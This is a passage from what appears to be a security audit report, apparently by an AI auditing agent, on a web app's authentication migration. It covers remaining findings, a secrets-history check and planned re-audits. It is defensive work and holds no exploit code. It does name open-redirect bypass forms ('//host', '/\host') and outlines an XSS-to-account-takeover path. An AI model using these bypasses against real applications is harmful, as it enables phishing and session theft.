  transaction commits the same `(user_id, course_slug, completed_at)` *after* this statement's
  snapshot is taken, `on conflict do nothing` returns nothing **and** the `union all` branch reads a
  snapshot that predates the commit — so both branches are empty and the caller gets a 500. That is a
  liveness bug, not a security one (it fails closed), and P1-3's fix makes the key server-derived,
  which mostly removes the scenario. Worth a retry if it ever shows up in logs.
- **`course_assignments` is defined in the schema and referenced by zero lines of code.** Dead table
  from the pre-migration design. Not a vulnerability; flagged so it is a decision rather than an
  oversight.
- **`/api/llm/*` remains unauthenticated** (`llm.js:573-576, 590, 612, 716` — `sessionLimiter` only,
  no `requireAuth`). Pre-existing and out of this audit's scope, but the calculus changed today:
  before the migration there was no session layer to attach; now there is, and adding `requireAuth`
  to the paid routes is a one-word edit per line that converts a denial-of-wallet surface into an
  authenticated one. Recommend it as part of the P1-2 pass. Related: `_llm-guard`'s per-IP limiter
  correctly uses `req.ip`, which on Render with `TRUST_PROXY_HOPS=1` should resolve properly — but
  confirm empirically after deploy, because if it resolves to Render's edge address instead, every
  user in the world shares one bucket.
- **The frontend beyond the auth seam and the CSP.** `alt-ego-app.html` is 857 KB in one file. I read
  the CSP, the seam (about lines 15,640–15,900), and the storage-key handling. I did **not** audit its
  `innerHTML` sinks, so I cannot rule out a DOM-XSS path that would reach
  `localStorage['altego.auth.session']`. Note that `profiles.chart` and `profiles.data` are arbitrary
  client jsonb stored and echoed back; today they only ever render for their own owner, so the
  exposure is self-XSS — that changes the day Brotherhood shares any profile field between users.
  Worth its own frontend pass.
- **GitHub alert surfaces are all off** — Dependabot alerts disabled (403), code scanning not enabled
  (403), secret scanning disabled (404). So "no alerts" here means "nothing was looking", not
  "nothing was found". The repo is **PRIVATE** and last pushed 2026-06-18, so none of this migration
  is on GitHub yet. Dependabot alerts are free on private repos — turn them on before the first push.
- **Not verified: whether the Supabase project still exists and whether that `service_role` key is
  still live.** Requires the Supabase console. P1-4 assumes the worst, which is the correct default.

### Secrets hygiene — verified clean

`git log --all -p -S` across the full history for `postgresql://`, `neon.tech`, and `GOCSPX-`:
**zero hits**. Every value in the live `server/.env` was matched against all tracked files; the only
hit is `LLM_MODEL` (a model name, not a credential). `server/.env` is untracked and gitignored
(`git check-ignore` confirms `.gitignore:9`). The only secret-adjacent string in a tracked file is
the Neon project identifier `mute-wave-97764949` in `DEPLOY_RUNBOOK.md:9,207` — an identifier, not a
credential, and it grants nothing on its own. `render.yaml` uses `sync: false` for all ten secrets so
no value is committed. The one open secrets issue is P1-4, and it is about a key that should not
exist at all rather than a key in the wrong place.

---

## For Vision (knowledge-gap topics)

- Safe redirect-target validation: why `startsWith('/')` is not a relative-URL check, how browsers resolve protocol-relative (`//host`) and backslash (`/\host`) forms, and the correct allowlist algorithm for a post-auth `returnTo` — including why signing a redirect target into an OAuth state parameter makes the CSRF defense vouch for the payload  [ultron alt-ego 2026-08-17 P1]
- Fail-closed configuration design: why gating security on `NODE_ENV === 'production'` inverts the safe default, and the pattern of requiring an explicit opt-in token (`ALLOW_DEV_AUTH=1`) for every degraded mode — traced across the three times this class has appeared in Kenneth's stack (dev-identity header, empty-bearer-token accepted, null-tenant resolving to a shared default)  [ultron alt-ego 2026-08-17 P1]
- What a signature actually attests to: an HMAC proves the server said it, not that it is true. Designing a verifiable credential — which claims must be server-derived from authoritative state, which may be self-reported and must be labelled as such, and why an idempotency key must never contain a client-controlled field  [ultron alt-ego 2026-08-17 P1]

---

## Next pass

1. **Re-audit after P1-1 through P1-4 land.** Today's auctus-portal re-verification found a
   regression *introduced by the remediation* that was worse than the original bug on one deploy
   mode. A fix is new code and earns the same scrutiny as the code it replaces. Specifically:
   re-check that the `returnTo` allowlist has no bypass, and that inverting the `AUTH_MODE` default
   does not break local dev in a way that gets "fixed" by re-adding a fallback.
2. **Live-database certification, once `DATABASE_URL` is available.** Two throwaway users, a genuine
   cross-user round trip on all four owner tables, and a check that the applied schema matches
   `0001_init.sql`. That is the Neon equivalent of the PG-5 live cert that closed the leadsignal RLS
   question — code-verified isolation is not the same as proven isolation, and this is the same gap
   the 2026-07-11 Rev Engine entry recorded.
3. **The 857 KB frontend, on its own.** DOM-XSS sinks, the `'unsafe-inline'` removal path, and the
   session-storage decision. It is the one surface where an XSS converts directly into a 14-day
   account takeover, and it is the least examined thing in this repo.
